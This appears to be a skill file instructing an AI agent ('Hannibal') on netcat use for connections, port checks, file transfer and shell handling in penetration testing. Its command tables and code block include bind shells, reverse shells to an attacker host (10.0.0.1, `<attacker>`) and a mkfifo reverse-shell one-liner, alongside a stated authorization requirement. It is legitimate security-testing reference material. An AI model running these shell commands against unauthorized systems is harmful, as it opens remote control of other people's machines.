---
name: netcat
description: Use this skill whenever a task involves raw TCP/UDP connections, opening a listener, catching a reverse shell, creating a bind shell, banner grabbing, manually probing a port, testing connectivity to a service, transferring a file over a socket, port knocking, simple port checks, piping data between hosts, or any use of netcat / nc / ncat. Trigger on phrases like "open a listener on port", "catch the reverse shell", "grab the banner", "connect to port X", "test if the port is open", "transfer this file with nc", "set up a bind shell", "netcat to", or any mention of netcat / nc / ncat directly — even if the user doesn't name it but the task is a raw socket connection, listener, or shell catcher.
---

# Netcat

## What It Is

Netcat is the TCP/UDP "swiss-army knife" — it reads and writes raw data across network sockets. It connects to or listens on arbitrary ports for banner grabbing, reverse/bind shells, file transfer, simple port checks, and piping data between hosts.

**Check installed:** `nc -h` (banner prints the variant: traditional, OpenBSD, or `ncat`)
**No root required** for high ports (≥1024). Binding a listener on a privileged port (<1024) needs root. **Variants differ:** the OpenBSD `nc` (Kali default) has **no `-e`**; the traditional `nc` and `ncat` (nmap) do. `ncat` adds TLS/SSL (`--ssl`), proxies, and access control. Confirm flags with `nc -h`.

---

## How It Works

1. **Connect or listen** — without `-l` it dials out to `host port`; with `-l` it binds and waits for one inbound connection.
2. **Pipe stdin/stdout over the socket** — anything typed (or piped in) is sent; anything received is printed. This makes it a transparent byte pump in either direction.
3. **Shells** — redirect a shell's I/O over the socket: a listener catches a reverse shell, or `-e /bin/sh` (where supported) serves a bind shell.
4. **File transfer** — redirect a file into the socket on one end and out of it on the other.
5. **Port checks** — `-z` (zero-I/O) opens and immediately closes to test reachability without sending data.

**Default behavior:** `nc host port` opens an interactive TCP connection and stays open until EOF or the peer closes; `nc -l port` waits for one connection then exits when it closes (`-k` keeps listening). UDP requires `-u`.

---

## Agent Integration — Hannibal

- **Invoke:** subprocess shell — `nc [options] host port` or `nc -lvnp <port>`. Listeners and interactive connections block; run them in the background and feed input via stdin/redirection rather than typing.
- **Privileges:** none for ports ≥1024; root only to bind a listener below 1024.
- **Timeouts:** a listener or open connection waits **indefinitely** — always pair with `-w <secs>` (connection/idle timeout) for probes, and impose an external time bound on shell catchers. `-z` scans are fast but add `-w 1` so dropped ports don't hang.
- **Exit codes:** `0` on a successful connection/operation; non-zero when the connection is refused or times out. With `-z`, exit status reflects whether the port was reachable (scriptable).
- **Nothing-found vs failure:** "Connection refused" = port closed (a valid result, not a tool error); a `-w` timeout with no banner = filtered/silent service; an immediate banner = open service. For `-z` scans, only `-v` reports which ports succeeded.
- **Cleanup:** kill backgrounded listeners (they hold the port). A `-e` bind/reverse shell leaves a live shell on the target — close it and remove any nc binary you uploaded. Delete transferred files if staging.
- **Chain output to:** **msfvenom**-generated stageless `*_reverse_tcp` shells are caught by an `nc -lvnp` listener; banners → service/version analysis; confirmed open ports → nmap `-sV` for deeper detection; use `ncat --ssl` when the service requires TLS.

---

## Decision Tree — Pick Your Command

| Goal | Command |
|------|---------|
| Connect / grab a banner | `nc -nv <host> <port>` |
| Catch a reverse shell | `nc -lvnp <port>` |
| Quick port check (no data) | `nc -zv -w1 <host> <port>` |
| Scan a port range | `nc -zv -w1 <host> <start>-<end>` |
| UDP connection / probe | `nc -u <host> <port>` |
| Serve a bind shell (if `-e` supported) | `nc -lvnp <port> -e /bin/sh` |
| Reverse shell from target (if `-e` supported) | `nc -e /bin/sh <attacker> <port>` |
| Reverse shell without `-e` (OpenBSD nc) | `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f\|/bin/sh -i 2>&1\|nc <atk> <port> >/tmp/f` |
| Receive a file | `nc -lvnp <port> > out.bin` |
| Send a file | `nc -nv <host> <port> < file.bin` |
| Keep listening after disconnect | add `-k` |
| TLS-wrapped connection | `ncat --ssl <host> <port>` |
| Bound idle/connect time | add `-w <secs>` |

---

## Key Options

| Flag | Description |
|------|-------------|
| `-l` | Listen mode (server) |
| `-p <port>` | Local source/listen port |
| `-n` | No DNS resolution (faster, avoids lookups) |
| `-v` / `-vv` | Verbose / more verbose (shows connection status) |
| `-z` | Zero-I/O mode — connect then close (port scanning) |
| `-u` | UDP instead of TCP |
| `-w <secs>` | Timeout for connects and idle connections |
| `-k` | Keep listening for new connections after one closes (server) |
| `-e <prog>` | Execute program on connect (traditional nc / ncat only — **not** OpenBSD nc) |
| `-s <addr>` | Source/bind address |
| `-4` / `-6` | Force IPv4 / IPv6 |

**`ncat` (nmap) extras:**

| Flag | Description |
|------|-------------|
| `--ssl` | Wrap the connection in TLS/SSL |
| `--ssl-cert` / `--ssl-key` | Server cert/key for an SSL listener |
| `--exec <cmd>` | Execute command (ncat's `-e` equivalent) |
| `--allow <ip>` / `--deny <ip>` | Allow/deny inbound hosts |
| `--proxy <host:port>` | Route through an HTTP/SOCKS proxy |
| `-C` | Send CRLF line endings (handy for HTTP) |

> A common listen combo is `-lvnp`: listen, verbose, no-DNS, on a fixed port.

---

## Common Commands

```bash
# Banner grab / manual service probe
nc -nv 192.168.1.10 22

# Reverse-shell catcher (run this; target connects back to you)
nc -lvnp 4444

# Quick port check with a 1s timeout
nc -zv -w1 192.168.1.10 80

# Scan a TCP range
nc -zv -w1 192.168.1.10 20-1024

# UDP probe
nc -u -v 192.168.1.10 161

# Bind shell on the target (traditional nc / ncat — has -e)
nc -lvnp 4444 -e /bin/sh

# Reverse shell FROM a target that has -e
nc -e /bin/sh 10.0.0.1 4444

# Reverse shell from a target WITHOUT -e (OpenBSD nc) — fifo trick
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 10.0.0.1 4444 > /tmp/f

# File transfer — receiver first, then sender
nc -lvnp 4444 > received.bin          # on receiver
nc -nv 192.168.1.10 4444 < file.bin   # on sender

# Manual HTTP request
printf 'GET / HTTP/1.0\r\n\r\n' | nc -nv example.com 80

# TLS service (use ncat)
ncat --ssl mail.example.com 465

# Persistent listener (handle multiple connects)
ncat -lvnk 4444
```

---

## Caveats

- **Authorization is mandatory.** Using netcat for shells, transfers, or scanning against systems you do not own or are not authorized to test is illegal.
- **Variant matters.** Kali's default OpenBSD `nc` has **no `-e`** — use the fifo/named-pipe reverse-shell trick, the traditional `nc`, or `ncat --exec`. Always check `nc -h`.
- **Listeners block forever.** Without `-w` (or external supervision) a listener or hung connection never returns — background it and bound the time.
- **No encryption in classic nc.** Traffic is plaintext and trivially sniffed/logged; use `ncat --ssl` when confidentiality matters.
- **`-z` scanning is crude.** It is far slower and noisier than nmap for ranges and gives less detail — use it for one-off checks, escalate to nmap for real scanning.
- **Reverse-shell payload must fit the target OS/shell** (`/bin/sh` vs `cmd.exe`/PowerShell). Match the catcher's port to what the payload dials.
- **`-k` and stray listeners hold ports** — clean them up so you don't block later runs or leave an exposed service.
